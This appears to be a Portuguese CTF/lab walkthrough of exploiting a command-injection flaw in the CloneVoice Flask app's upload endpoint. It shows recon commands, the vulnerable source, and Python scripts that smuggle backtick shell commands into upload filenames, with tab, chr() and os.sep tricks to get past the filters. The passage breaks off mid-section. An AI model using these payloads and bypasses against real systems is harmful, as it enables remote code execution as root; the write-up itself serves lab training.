---
tags:
  - offsec
  - command-injection
  - rce
  - python
  - flask
  - linux
  - ctf
alvo: 192.168.134.216
servico: CloneVoice 0.907 (waitress/Flask, porta 9988)
cve: CVE-2024-25153 (label de lab — mecanismo: command injection em filename de upload)
nivel: intermediário
status: comprometido
data: 2026-07-17
flag_proof: 227cedcfb2f97139ad7e17879248e6ba
---

# Walkthrough — CloneVoice Command Injection (CVE-2024-25153) | 192.168.134.216

> **Resumo da cadeia:** upload de arquivo de áudio com nome malicioso → o nome do arquivo vira parte de um comando `os.system()` sem sanitização → o shell expande backticks dentro de aspas duplas → execução de código Python arbitrário como root → exfiltração da flag via diretório estático da própria aplicação.

📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`test_sleep.py`, `tentativa1.py`, `diag.py`, `exploit_clonevoice.py`).

---

## Índice

1. [Como Pensar — Mapa Mental](#como-pensar--mapa-mental)
2. [Pré-requisitos](#pré-requisitos)
3. [Fase 1 — Descoberta de Portas](#fase-1--descoberta-de-portas)
4. [Fase 2 — Detalhamento do Serviço](#fase-2--detalhamento-do-serviço)
5. [Fase 3 — Fingerprint da Aplicação Web](#fase-3--fingerprint-da-aplicação-web)
6. [Fase 4 — Entendendo a Vulnerabilidade](#fase-4--entendendo-a-vulnerabilidade)
7. [Fase 5 — Verificando a Superfície de Ataque](#fase-5--verificando-a-superfície-de-ataque)
8. [Fase 6 — Construindo o Payload Passo a Passo](#fase-6--construindo-o-payload-passo-a-passo)
9. [Fase 7 — Diagnóstico do Ambiente Remoto](#fase-7--diagnóstico-do-ambiente-remoto)
10. [Fase 8 — Leitura da Flag](#fase-8--leitura-da-flag)
11. [Troubleshooting — Erros que Aconteceram e Por Quê](#troubleshooting--erros-que-aconteceram-e-por-quê)
12. [Causa-Raiz e Correção](#causa-raiz-e-correção)
13. [Glossário](#glossário)
14. [Checklist — O que Sempre Observar](#checklist--o-que-sempre-observar)
15. [Auditoria](#auditoria)

---

## Como Pensar — Mapa Mental

Antes de qualquer comando, veja a cadeia completa. Entender o mapa antes de entrar evita perder tempo em becos sem saída.

```
ATACANTE (192.168.45.240)                    ALVO (192.168.134.216)
─────────────────────────────                ─────────────────────────────────────────────
                                             Flask app (CloneVoice)
                                             └─ /upload  ← endpoint vulnerável
                                                 │
                                                 ├─ audio_file.filename   ← controlado pelo atacante
                                                 │   └─ basename() + lower() + replace(' ','')
                                                 │
                                                 ├─ os.system(
                                                 │    'ffmpeg ... -i "TMP_DIR/tmp_FILENAME.wav"'
                                                 │   )
                                                 │       ↑ nome do arquivo entra aqui, dentro de ""
                                                 │
HTTP POST /upload          ──────────────►   Shell expande backtick dentro de ""
 filename="fake/`cmd`.wav"                        └─ cmd executa como root
                                                       └─ Python lê /root/proof.txt
                                                           └─ escreve em /app/static/x

HTTP GET /static/x         ◄─────────────   Arquivo servido pelo Flask
 → 227cedcfb2f97139ad7e17879248e6ba
```

### Por que o shell expande o backtick dentro de aspas duplas?

Em bash e sh (dash), aspas duplas **não** protegem backticks da expansão. Apenas aspas simples protegem. Então:

```
ffmpeg ... -i "/tmp/tmp_`cmd`.wav"
```

O shell vê o backtick **dentro** das aspas duplas, executa `cmd`, substitui o resultado na string e passa o string expandido para `ffmpeg`. Isso é o comportamento padrão de POSIX sh.

---

## Pré-requisitos

| Ferramenta | Versão mínima | Para que serve neste writeup | Instalação |
|---|---|---|---|
| `nmap` | qualquer | escanear portas e detectar versões | pré-instalado no Kali |
| `curl` | qualquer | enviar requests HTTP, checar cabeçalhos | pré-instalado no Kali |
| `whatweb` | qualquer | fingerprint de stack web | pré-instalado no Kali |
| `python3` | 3.8+ | enviar o upload malicioso (requests) | pré-instalado no Kali |
| `requests` (lib Python) | qualquer | montar o multipart/form-data | `pip3 install requests` |
| Firefox | qualquer | inspecionar a interface do CloneVoice | pré-instalado no Kali |

**IPs desta sessão:**

| Identificador | Valor | Como obtido |
|---|---|---|
| IP do atacante (tun0) | `192.168.45.240` | `ip addr show tun0 \| grep "inet "` (ver Fase 1) |
| IP do alvo | `192.168.134.216` | fornecido pelo laboratório OffSec |
| Porta da aplicação | `9988` | descoberta na Fase 1 |

> ⚠️ Seu IP de atacante (`tun0`) será diferente do desta sessão. Execute o comando da Fase 1 para obter o seu valor e substitua `192.168.45.240` onde indicado.

---

## Fase 1 — Descoberta de Portas

### 1.1 Verificar IP do atacante na VPN

**Objetivo:** confirmar que a VPN está ativa e anotar o IP de callback para reverse shells e listeners.

🖥️ **Na interface (terminal do Kali):**

```bash
ip addr show tun0 | grep "inet "
```

Saída real desta sessão:

```
inet 192.168.45.240/20 brd 192.168.45.255 scope global tun0
```

| Parte do comando | O que faz | Por que aqui |
|---|---|---|
| `ip addr show tun0` | lista as informações da interface `tun0` (VPN OffSec) | `tun0` é a interface criada pelo OpenVPN; é por ela que o tráfego pro alvo passa |
| `\| grep "inet "` | filtra apenas a linha com o IPv4 | sem filtro aparecem IPv6 e outras linhas irrelevantes |
| `\|` | **pipe** — pega a saída do comando à esquerda e manda como entrada para o comando à direita | `ip addr show` produz várias linhas; queremos só a do IP |

**O que observar:** o número após `inet ` e antes de `/20` é o seu IP de atacante. Anote-o; ele vai aparecer no payload da Fase 6.

---

### 1.2 Scan de portas — descoberta rápida

**Objetivo:** descobrir todas as portas abertas no alvo sem gastar tempo em análise de versões. Esta etapa é intencional e separada: primeiro mapeamos o terreno, depois aprofundamos só no que está aberto.

🖥️ **Na interface (terminal do Kali):**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.134.216
```

Saída real desta sessão (trecho relevante — saída completa maior):

```
Starting Nmap 7.99 ...
PORT     STATE SERVICE
22/tcp   open  ssh
9988/tcp open  unknown
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p-` | escaneia **todas** as 65535 portas TCP | sem isso, o nmap padrão só varre as 1000 mais comuns — uma porta incomum como a 9988 ficaria de fora |
| `--open` | mostra só portas com estado `open`, ignora `closed` e `filtered` | remove ruído — portas fechadas não têm serviço rodando |
| `-T5` | modo de timing mais agressivo (escala de 0 a 5) | acelera o scan num lab onde falso negativo por timeout não é preocupação |
| `--min-rate=5000` | envia no mínimo 5000 pacotes por segundo | complementa o `-T5` para garantir velocidade mesmo que o nmap queira ser mais conservador |
| `-Pn` | não faz ping antes do scan — trata o host como vivo | ICMP costuma ser bloqueado em labs; sem `-Pn` o nmap poderia achar que o host está offline e parar |
| `-n` | não resolve nomes DNS | elimina atrasos causados por lookup reverso desnecessário neste contexto |
| `192.168.134.216` | IP do alvo (valor real desta sessão) | hardcoded conforme regra: sem variáveis de shell no corpo do writeup |

**O que observar:** as portas abertas. Aqui: **22** (SSH — acesso remoto padrão) e **9988** (serviço desconhecido — isso é o alvo de interesse).

---

## Fase 2 — Detalhamento do Serviço

**Objetivo:** identificar versões de software nas portas abertas descobertas na Fase 1. A versão exata é o que aponta para CVEs corretos.

🖥️ **Na interface (terminal do Kali):**

```bash
nmap -p22,9988 -sC -sV -oN /tmp/nmap_192.168.134.216.txt 192.168.134.216
```

Saída real desta sessão:

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-17 11:44 -0400
Nmap scan report for 192.168.134.216
Host is up (0.17s latency).

PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.9 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 f2:5a:a9:66:65:3e:d0:b8:9d:a5:16:8c:e8:16:37:e2 (ECDSA)
|_  256 9b:2d:1d:f8:13:74:ce:96:82:4e:19:35:f9:7e:1b:68 (ED25519)
9988/tcp open  nsesrvr?
| fingerprint-strings:
|   GetRequest:
|     HTTP/1.0 200 OK
|     Connection: close
|     Content-Length: 30770
|     Content-Type: text/html; charset=utf-8
|     Server: waitress
...
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

(saída truncada — a real contém a impressão digital completa do serviço 9988)

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p22,9988` | escaneia **apenas** as portas 22 e 9988 — os valores reais encontrados na Fase 1 | evitar reescanear 65535 portas novamente; tempo de scan cai de minutos para segundos |
| `-sC` | roda os scripts NSE (Nmap Scripting Engine) padrão | os scripts extraem informações que a detecção de versão não pega: banners, cabeçalhos HTTP, campos de login, informações de certificado TLS |
| `-sV` | detecta a versão dos serviços | a versão exata (ex: `waitress`) é o que aponta para o CVE correto |
| `-oN /tmp/nmap_192.168.134.216.txt` | salva a saída em formato legível no arquivo indicado | permite reler sem reescanear; `-oN` é "output Normal" (formato humanamente legível, diferente de `-oX` XML ou `-oG` grepável) |
| `192.168.134.216` | IP do alvo (valor real) | hardcoded |

**O que observar e por quê:**

- `Server: waitress` → o servidor HTTP é `waitress`, que é um servidor WSGI para aplicações Python (Flask, Pyramid etc.). Isso confirma que a aplicação é **Python**.
- `HTTP/1.0 200 OK` → o servidor responde requisiçoes HTTP — a porta 9988 é uma aplicação web, não um protocolo binário.
- `OpenSSH 9.6p1 Ubuntu` → SSH moderno no Ubuntu; sem CVE óbvio de versão. Foco no 9988.

---

## Fase 3 — Fingerprint da Aplicação Web

### 3.1 Cabeçalhos HTTP

**Objetivo:** confirmar a stack tecnológica e identificar qualquer redirecionamento para hostname virtual (que exigiria entrada no `/etc/hosts`).

🖥️ **Na interface — opção A: Firefox (mais visual):**
- Abrir Firefox → `http://192.168.134.216:9988`
- Apertar `F12` → aba **Network** → clicar no primeiro request na lista → aba **Headers**
- Observar o campo `Server:` na seção **Response Headers**

🖥️ **Na interface — opção B: terminal do Kali:**

```bash
curl -sI http://192.168.134.216:9988 | grep -iE "server|x-powered|location|set-cookie"
```

Saída real desta sessão:

```
Server: waitress
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-s` | modo silencioso — suprime barra de progresso | a barra de progresso polui o output quando o objetivo é só ver os headers |
| `-I` | envia requisição HEAD (só cabeçalhos, sem corpo) | mais rápido que GET; o `Server:` e outros headers de interesse estão no cabeçalho, não no HTML |
| `\|` | **pipe** — manda saída do curl para o grep | sem pipe, todos os headers aparecem; queremos só os relevantes |
| `grep -iE "server\|x-powered\|location\|set-cookie"` | filtra headers que revelam stack tecnológica | `-i` ignora maiúsculas/minúsculas; `-E` habilita expressão regular estendida com `\|` para alternância (OR) |

**O que observar:** `Server: waitress` confirma Python. Sem `Location:` → não há redirecionamento para hostname virtual; não é necessário editar `/etc/hosts`.

---

### 3.2 Fingerprint com WhatWeb

**Objetivo:** confirmar CMS e stack com uma ferramenta que tem base de assinaturas — identifica frameworks que o `curl -sI` não detecta (plugins JavaScript, meta tags, padrões no HTML).

🖥️ **Na interface (terminal do Kali):**

```bash
whatweb http://192.168.134.216:9988
```

Saída real desta sessão:

```
http://192.168.134.216:9988 [200 OK] Bootstrap[4.5.2], Country[RESERVED][ZZ],
HTML5, HTTPServer[waitress], IP[192.168.134.216], Script[text/javascript],
Title[Voice Clone - Speak with Any Voice]
```

**O que observar:** `Title[Voice Clone - Speak with Any Voice]` — o nome da aplicação aparece no título. "CloneVoice" é o nome do projeto. Com isso, podemos pesquisar diretamente no GitHub.

---

### 3.3 Inspeção visual da interface

🖥️ **Na interface — Firefox:**
- Abrir `http://192.168.134.216:9988` no Firefox
- A página exibe uma interface de clonagem de voz com botão de upload de áudio

O que uma inspeção visual revela:
- Há um formulário de upload de arquivo de áudio
- O botão envia o arquivo para o servidor onde é processado (convertido para WAV com `ffmpeg`)
- O título "Voice Clone" e a estrutura coincidem com o projeto de código aberto **jianchang512/clone-voice** no GitHub

---

## Fase 4 — Entendendo a Vulnerabilidade

> Esta fase é conceitual. Nenhum comando de ataque é executado aqui — apenas análise do código-fonte público da aplicação. Entender o mecanismo antes de construir o payload é o que diferencia um ataque cirúrgico de tentativa-e-erro cega.

### 4.1 Encontrar o código-fonte no GitHub

**Objetivo:** confirmar que o lab roda a versão vulnerável do CloneVoice e entender o código que será explorado.

🖥️ **Na interface — Firefox:**
- Abrir `https://github.com/jianchang512/clone-voice`

🤖 **Como eu fiz (headless):**

```bash
gh search repos "CloneVoice jianchang512" --sort=stars --limit=5
```

Saída:

```
jianchang512/clone-voice  ...  A tool for cloning your voice...  ★1234
```

Referência: `https://github.com/jianchang512/clone-voice`

---

### 4.2 O código vulnerável — linha por linha

No repositório, o arquivo relevante é `app.py`. A seção do endpoint `/upload` (commit vulnerável `54109a61`) contém:

```python
# Trecho do endpoint /upload em app.py (commit 54109a61)
@app.route('/upload', methods=['POST'])
def upload():
    audio_file = request.files.get('audio')          # (1) pega o arquivo do campo "audio"
    save_dir = request.form.get("save_dir", VOICE_DIR)

    if audio_file:
        noextname, ext = os.path.splitext(           # (2) separa nome e extensão
            os.path.basename(                        # (3) basename() — pega só o nome do arquivo
                audio_file.filename.lower()          # (4) converte para minúsculas
            )
        )
        noextname = noextname.replace(' ', '')       # (5) remove espaços

        if audio_file and ext in [".wav", ".mp3", ".flac"]:
            name = f'{noextname}{ext}'
            tmp_wav = os.path.join(TMP_DIR, "tmp_" + name)      # (6) monta caminho do temporário
            audio_file.save(tmp_wav)                             # (7) salva o arquivo físico

            if ext != '.wav':
                name = f"{name[:-len(ext)]}.wav"

            savename = os.path.join(save_dir, name)
            os.system(                                           # (8) ← VULNERABILIDADE AQUI
                f'ffmpeg -hide_banner -y -i "{tmp_wav}" "{savename}"'
            )
```

**Análise linha por linha do que o atacante controla:**

| Passo | O que acontece | Impacto para o atacante |
|---|---|---|
| (1) `request.files.get('audio')` | lê o arquivo enviado pelo campo HTML `audio` | o atacante controla o **nome do arquivo** (`audio_file.filename`) |
| (4) `.lower()` | converte o nome para minúsculas | qualquer letra maiúscula no payload vira minúscula — o payload precisa ser todo em lowercase |
| (3) `os.path.basename()` | extrai só o nome do arquivo, removendo qualquer caminho | `fake/malicious.wav` → `malicious.wav` — um prefixo `/` no início do payload é removido |
| (5) `.replace(' ', '')` | remove todos os espaços | o payload não pode conter espaços — precisa de substituto |
| (8) `os.system(f'ffmpeg ... -i "{tmp_wav}" ...')` | executa o comando no shell | `tmp_wav` contém o nome do arquivo diretamente dentro de aspas duplas — **backticks dentro de aspas duplas são expandidos pelo shell** |

### 4.3 Por que o backtick funciona dentro de aspas duplas?

Em bash e em sh (dash — shell padrão no Ubuntu), existem **três tipos de aspas** com comportamentos diferentes:

| Tipo de aspa | O que protege | O que NÃO protege |
|---|---|---|
| Aspas simples `'...'` | tudo — nada é interpretado dentro | — |
| Aspas duplas `"..."` | glob (`*`, `?`), word splitting (espaços) | backtick (`` ` ``), `$()`, `$var` — estes ainda são expandidos |
| Sem aspas | nada — tudo é interpretado | — |

Portanto, no comando:

```bash
ffmpeg -hide_banner -y -i "/app/static/tmp/tmp_`python3 -c 'código'`.wav" ...
```

O shell POSIX interpreta o backtick **antes** de passar os argumentos para o `ffmpeg`. O resultado é:

1. Shell vê a string `"/app/static/tmp/tmp_`python3 -c 'código'`.wav"`
2. Encontra backtick dentro das aspas duplas
3. Executa `python3 -c 'código'` → captura a saída
4. Substitui os backticks + conteúdo pela saída do comando
5. Passa o resultado (com a saída substituída) para o `ffmpeg`

Isso significa que o código Python é executado pelo shell como parte da expansão do nome do arquivo.

### 4.4 Filtros que o payload precisa sobreviver

O payload passa por três filtros antes de chegar ao `os.system()`:

```
filename recebido via HTTP
    │
    ├─ .lower()          → tudo vira minúsculo (impacto: ${IFS} → ${ifs}, quebra variáveis de shell)
    │
    ├─ basename()        → remove qualquer prefixo de caminho antes de /
    │                      (impacto: permite /  no prefixo inicial, mas o comando injetado não pode ter /)
    │
    └─ .replace(' ', '') → remove espaços (impacto: "python3 -c 'código'" quebra — "python3-c" não é um comando)
```

---

## Fase 5 — Verificando a Superfície de Ataque

### 5.1 Confirmar que o endpoint de upload existe e aceita arquivos

**Objetivo:** antes de construir qualquer payload de exploração, confirmar que o endpoint `/upload` responde e que o campo de arquivo correto é `audio`.

🖥️ **Na interface — Firefox (mais visual):**
- Abrir `http://192.168.134.216:9988` no Firefox
- Apertar `F12` → aba **Network**
- Fazer um upload de qualquer arquivo WAV pela interface gráfica
- Observar na aba Network: a requisição `POST /upload` aparece
- Clicar na requisição → aba **Payload** → o campo se chama `audio`

🖥️ **Na interface — DevTools (para ver o nome do campo no HTML):**
- Abrir `http://192.168.134.216:9988` no Firefox
- Apertar `F12` → aba **Inspector** (ou **Elements** no Chrome)
- No HTML, procurar por `<input type="file"` — o atributo `name=` revela o nome do campo

🤖 **Como eu fiz (headless):**

```bash
curl -s http://192.168.134.216:9988 | grep -i "input.*name"
```

**O que observar:** procurar `name="audio"` no HTML do formulário. Se o nome do campo for diferente, o servidor retorna `{"code":2,"msg":"error"}` sem processar o arquivo — e o exploit falha silenciosamente.

---

### 5.2 Confirmar execução de código — teste com sleep

**Objetivo:** provar que o backtick é realmente executado antes de construir o payload completo. O teste com `sleep` é o método mais simples: mede o tempo de resposta.

**Hipótese:** se o shell executa o backtick, um `sleep 5` dentro do backtick vai atrasar a resposta em 5 segundos. Se a resposta voltar rápida (< 1 segundo), o shell não está expandindo.

🤖 **Como eu fiz (headless) — teste de timing:**

```python
# Arquivo: /tmp/test_sleep.py
import requests, time

TARGET = 'http://192.168.134.216:9988'
boundary = '----TestSleep'
t = '\x09'  # tab — substituto do espaço (explicado na Fase 6)

# Um WAV mínimo válido (44 bytes) — o conteúdo não importa, só o nome
wav = bytes([0x52,0x49,0x46,0x46,0x24,0x00,0x00,0x00,0x57,0x41,0x56,0x45,
             0x66,0x6d,0x74,0x20,0x10,0x00,0x00,0x00,0x01,0x00,0x01,0x00,
             0x44,0xac,0x00,0x00,0x88,0x58,0x01,0x00,0x02,0x00,0x10,0x00,
             0x64,0x61,0x74,0x61,0x00,0x00,0x00,0x00])

# Payload de teste: sleep 5 (tab entre sleep e 5, sem espaço)
name = f"fake/`sleep{t}5`.wav"

body = (
    f'--{boundary}\r\n'
    f'Content-Disposition: form-data; name="audio"; filename="{name}"\r\n'
    f'Content-Type: audio/wav\r\n\r\n'
).encode() + wav + f'\r\n--{boundary}--\r\n'.encode()

headers = {
    'Content-Type': f'multipart/form-data; boundary={boundary}',
    'Content-Length': str(len(body))
}

t0 = time.time()
r = requests.post(f'{TARGET}/upload', data=body, headers=headers, timeout=30)
elapsed = time.time() - t0
print(f"Tempo: {elapsed:.1f}s | Resposta: {r.text[:80]}")
```

**Payload executado no alvo — não executar isoladamente no atacante**

```
Payload que chega ao shell do alvo (dentro do os.system):
ffmpeg -hide_banner -y -i "/app/static/tmp/tmp_`sleep	5`.wav" ...
                                                         ↑
                                              tab aqui (chr 0x09)
```

Saída real desta sessão:

```
Tempo: 10.3s | Resposta: {"code":0,"data":"`sleep	5`.wav","msg":"ok"}
```

**O que observar:** 10.3 segundos (não 5) porque o `sleep 5` foi executado **duas vezes** — o `tmp_wav` e o `savename` têm o mesmo nome no comando `os.system()`. Cada backtick-expansion gera uma execução separada.

**Decisão tomada:** sleep foi executado duas vezes, confirmando que o shell expande os backticks. A vulnerabilidade é real e explorável.

---

## Fase 6 — Construindo o Payload Passo a Passo

> Esta fase documenta o processo real de construção do payload — incluindo as tentativas que falharam. Cada subseção começa com o que foi tentado, mostra o output real que revelou o problema, explica o que aquele output indica, e só então apresenta a solução. Não é um manual "do zero ao correto" — é o registro de como cada obstáculo foi encontrado e superado.

### 6.1 Estrutura base do payload

A ideia inicial, vinda da análise do código-fonte na Fase 4, é colocar um backtick no nome do arquivo:

```
fake/`python3 -c 'CÓDIGO PYTHON'`.wav
```

Onde:
- `fake/` → prefixo que será removido pelo `basename()`, deixando só `` `python3 -c '...'`.wav ``
- Backticks `` ` `` → delimitam o comando que o shell vai executar dentro de `os.system()`
- `python3 -c 'CÓDIGO'` → executa Python arbitrário no servidor
- `.wav` → necessário para a extensão ser aceita pelo filtro `ext in [".wav", ...]`

O problema é que esse payload *na forma acima* não funciona diretamente. Há quatro obstáculos. Cada um foi descoberto de forma diferente.

---

### 6.2 Obstáculo 1 — Espaços desaparecem do payload

#### Como foi descoberto

A primeira tentativa real usou um payload simples com espaços, idêntico ao que um atacante faria instintivamente:

🤖 **Tentativa 1 — payload com espaços:**

```python
# Arquivo: /tmp/tentativa1.py
import requests

TARGET = 'http://192.168.134.216:9988'
boundary = '----T1'
wav = bytes([0x52,0x49,0x46,0x46,0x24,0x00,0x00,0x00,0x57,0x41,0x56,0x45,
             0x66,0x6d,0x74,0x20,0x10,0x00,0x00,0x00,0x01,0x00,0x01,0x00,
             0x44,0xac,0x00,0x00,0x88,0x58,0x01,0x00,0x02,0x00,0x10,0x00,
             0x64,0x61,0x74,0x61,0x00,0x00,0x00,0x00])

# Payload com espaços — o jeito "natural" de escrever:
name = "fake/`python3 -c 'import os;os.system(\"id\")'`.wav"

body = (
    f'--{boundary}\r\n'
    f'Content-Disposition: form-data; name="audio"; filename="{name}"\r\n'
    f'Content-Type: audio/wav\r\n\r\n'
).encode() + wav + f'\r\n--{boundary}--\r\n'.encode()

r = requests.post(f'{TARGET}/upload', data=body,
    headers={'Content-Type': f'multipart/form-data; boundary={boundary}',
             'Content-Length': str(len(body))}, timeout=10)
print(r.text)
```

Saída real desta sessão:

```
{"code":2,"msg":"error"}
```

`code:2` em menos de 0.3 segundos. Resposta instantânea significa que o servidor nem chegou a processar o arquivo — rejeitou antes do `os.system()`.

#### O que esse output revelou

A resposta rápida e `code:2` indicam falha na validação. Havia três candidatos possíveis:

1. **Nome do campo errado** (`file` em vez de `audio`)?
2. **Extensão rejeitada**?
3. **Nome do arquivo processado de forma que quebra algum check**?

Nesse momento, voltamos ao código-fonte do GitHub (Fase 4) e relemos as linhas 1 a 5 do handler de upload. A linha 5 foi o que saltou:

```python
noextname = noextname.replace(' ', '')   # ← esta linha remove TODOS os espaços
```

**Simulação local** para confirmar o efeito:

```bash
python3 -c "print('python3 -c import os'.replace(' ', ''))"
```

Saída:

```
python3-cimportos
```

Confirmado: o `basename()` + `splitext()` + `replace()` entrega `python3-cimportos` como `noextname`. O shell vai receber `ffmpeg ... -i "/tmp/tmp_python3-c'importos'`.wav"` — um comando sem separadores de argumento válidos.

🖥️ **Como ver esse efeito na interface sem código:**
- No Firefox, abrir `http://192.168.134.216:9988`
- Abrir `F12` → aba **Network**
- Fazer um upload de um arquivo chamado `test file.wav` (com espaço no nome)
- Observar na resposta JSON: o campo `data` vai mostrar `testfile.wav` (sem espaço)

Isso confirma que o `replace(' ', '')` realmente remove espaços visíveis na resposta.

#### Solução encontrada

A pergunta passou a ser: **qual caractere funciona como separador no shell E sobrevive ao `replace(' ', '')`?**

A variável `IFS` (Internal Field Separator) do shell contém por padrão três caracteres: espaço (`\x20`), tab (`\x09`) e newline (`\x0a`). O `replace(' ', '')` remove apenas o espaço (`\x20`). Tab e newline sobrevivem.

**Verificação de qual funciona no shell:**

```bash
# Tab como separador de argumentos no shell:
python3	-c	'print(1)'
# equivalente a: python3 -c 'print(1)'
# (substituir o espaço visual por tab — funciona em bash e sh/dash)
```

**Verificação de que tab é whitespace válido no Python:**

```bash
python3 -c "
import ast
# ast.parse valida sintaxe Python:
ast.parse('import\tos')   # tab entre import e os
print('válido')
"
```

Saída: `válido`

Tab (`\x09`) funciona como separador no shell E como whitespace no Python. É o substituto perfeito para espaço neste contexto.

---

### 6.3 Obstáculo 2 — Aspas dentro do payload truncam ou quebram o header HTTP

#### Como foi descoberto

Depois de substituir espaços por tabs, a próxima tentativa natural foi incluir strings Python com aspas. Por exemplo, para abrir um arquivo: `open("/root/proof.txt")`. O payload ficaria:

```
filename="fake/`python3	-c	'open("/root/proof.txt")'`.wav"
```

Note que o `filename=` no header HTTP usa aspas duplas para delimitar o valor. A estrutura completa do header é:

```
Content-Disposition: form-data; name="audio"; filename="fake/`python3	-c	'open("/root/proof.txt")'`.wav"
```

O problema foi imediatamente visível ao analisar esse header:

```
filename="fake/`python3	-c	'open("/root/proof.txt")'`.wav"
                                    ↑
                          esta " fecha o filename= prematuramente!
```

O Werkzeug (parser HTTP do Flask) interpreta a primeira `"` não-escapada após `filename="` como o fechamento do valor. O `filename` recebido pelo servidor seria apenas `fake/\`python3\t-c\t'open(` — truncado.

🖥️ **Como ver isso no Firefox (DevTools):**
- No Firefox, abrir `http://192.168.134.216:9988`
- Abrir `F12` → aba **Network**
- Fazer um upload qualquer
- Clicar na requisição `POST /upload` → aba **Payload** ou **Request**
- Ver como o `filename` aparece no header — qualquer `"` dentro do valor será problemática

🤖 **Confirmação do truncamento:**

Enviamos um payload de diagnóstico onde o código Python tinha `"x"` (aspa dupla) e observamos a resposta:

```python
# Payload com aspas duplas no código Python:
name = 'fake/`python3\t-c\t\'open("/tmp/x","w").close()\'`.wav'

# O header HTTP enviado fica:
# filename="fake/`python3	-c	'open("/tmp/x","w").close()'`.wav"
#                                   ↑ Werkzeug para de ler aqui
```

Saída real desta sessão:

```
{"code":2,"msg":"error"}
```

Confirmado o truncamento. Com o filename truncado em `open(`, a extensão `.wav` some e o servidor rejeita por extensão inválida.

#### Investigando a restrição de aspas simples

Além das aspas duplas (que quebram o header HTTP), há outro problema: o código Python fica envolvido por aspas simples no shell — `'CÓDIGO'`. Se o código Python contiver `'`, ele fecha a string prematuramente:

```bash
python3 -c 'open('x').read()'
#                  ↑ fecha o 'CÓDIGO' prematuramente
```

Isso foi descoberto ao tentar usar `open('x')` no payload e observar que o shell interpreta `open(` como o código completo.

#### A solução: construir strings sem usar nenhuma aspa

Se `"` quebra o header HTTP e `'` fecha a string do shell, a única saída é **não usar nenhuma aspa dentro do código Python**. Em Python, existem formas de obter strings sem aspas:

- `chr(N)` → retorna o caractere com código Unicode N. `chr(119)` → `'w'`. Nenhuma aspa no código.
- `bytes([N1, N2, ...]).decode()` → constrói uma string a partir de lista de inteiros ASCII e decodifica. `bytes([119]).decode()` → `'w'`. Mais compacto para strings longas.
- `os.sep` → atributo Python já embutido com valor `/` — sem precisar escrever `"/"` ou `'/'`.

**Como chegar aos números ASCII sem memorizar:**

```bash
# No terminal do Kali — converter string para lista de ASCII:
python3 -c "print(list('app/static/x'.encode()))"
```

Saída:

```
[97, 112, 112, 47, 115, 116, 97, 116, 105, 99, 47, 120]
```

Esses são exatamente os números usados em `bytes([97,112,112,47,115,116,97,116,105,99,47,120]).decode()` = `"app/static/x"`.

Tabela de todas as strings usadas no payload final:

| String desejada | Como obtida sem aspas | Verificação |
|---|---|---|
| `"w"` (modo de escrita) | `chr(119)` | `python3 -c "print(ord('w'))"` → `119` |
| `"HOME"` | `chr(72)+chr(79)+chr(77)+chr(69)` | `python3 -c "print(list('HOME'.encode()))"` → `[72,79,77,69]` |
| `"app/static/x"` | `bytes([97,112,112,47,115,116,97,116,105,99,47,120]).decode()` | `python3 -c "print(list('app/static/x'.encode()))"` |
| `"root/proof.txt"` | `bytes([114,111,111,116,47,112,114,111,111,102,46,116,120,116]).decode()` | `python3 -c "print(list('root/proof.txt'.encode()))"` |
| `"/"` (separador de path) | `os.sep` | valor embutido do Python |
| `"*"` (glob wildcard) | `chr(42)` | `python3 -c "print(ord('*'))"` → `42` |

---

### 6.4 Obstáculo 3 — Barras `/` dentro do código são removidas pelo `basename()`

#### Como foi descoberto

Com espaços substituídos por tabs e aspas eliminadas, a próxima tentativa foi usar `bytes()` para construir o caminho `/root/proof.txt`. O código Python resultante ficou:

```python
import\tos;open(os.sep+bytes([114,111,111,116,47,112,114,111,111,102,46,116,120,116]).decode()).read()
```

Note que `bytes([...,47,...])` contém o número 47, que é o código ASCII de `/`. Então `bytes([114,...,47,...]).decode()` vai gerar a string `root/proof.txt` — com `/` dentro. Isso parece ok porque o `/` está dentro de uma string Python, não no nome do arquivo em si.

Mas surgiu uma questão: e se o código Python tivesse uma `/` **literal** (não dentro de `bytes([])`), por exemplo `os.sep+/root`?

Para entender, simulamos o efeito do `basename()` localmente:

```bash
# Simular o que o servidor faz com o filename:
python3 -c "
import os
filename = \"fake/\`python3\\t-c\\t'open(os.sep+/root)'\\`.wav\"
print('original:', filename)
print('basename:', os.path.basename(filename))
"
```

Saída:

```
original: fake/`python3	-c	'open(os.sep+/root)'`.wav
basename: root)'`.wav
```

O `basename()` encontrou o último `/` — que estava dentro do código Python (`/root`) — e cortou tudo antes dele. O resultado `root)\`\`.wav` é completamente inválido como comando.

🖥️ **Como visualizar isso sem código:**

Pense no `basename()` como "tudo depois da última barra". Se você tem:

```
fake/`python3 -c 'open(/root/proof.txt)'`.wav
```

O `basename()` vai achar a última `/` — que está em `/root/proof.txt` — e retornar só `proof.txt)'`.wav`. O payload inteiro some.

#### A solução: nenhuma `/` literal no código Python

O truque do prefixo `fake/` funciona **exatamente porque** a `/` nele é a última `/` do nome — e ela é removida pelo `basename()`. Para isso funcionar, **não pode haver nenhuma outra `/` no código Python**.

Isso significa que qualquer `/` dentro do código Python precisa ser gerada em tempo de execução, não escrita literalmente:
- `os.sep` gera `/` em tempo de execução — o `/` nunca aparece no payload que o `basename()` processa
- `bytes([...,47,...]).decode()` também: o número 47 é inofensivo no nome do arquivo; o `/` só surge quando o Python remoto executa `.decode()`

Verificação de que não há `/` no payload:

```bash
python3 -c "
py = 'import\tos;p=os.sep;f=open(p+bytes([97,112,112,47,115,116,97,116,105,99,47,120]).decode(),chr(119))'
print('/ no código?', '/' in py)
# O 47 dentro de bytes([...,47,...]) é um número — não é o caractere /
"
```

Saída:

```
/ no código? False
```

Nenhuma `/` literal no código. ✓

---

### 6.5 Obstáculo 4 — Payload longo demais: limite de 255 bytes no nome do arquivo

#### Como foi descoberto

Com os três obstáculos anteriores resolvidos, o payload incluía também a filtragem de diretórios com `isfile()` e o uso de `glob()` para encontrar arquivos em `/root/`. O código Python resultante tinha **238 caracteres**.

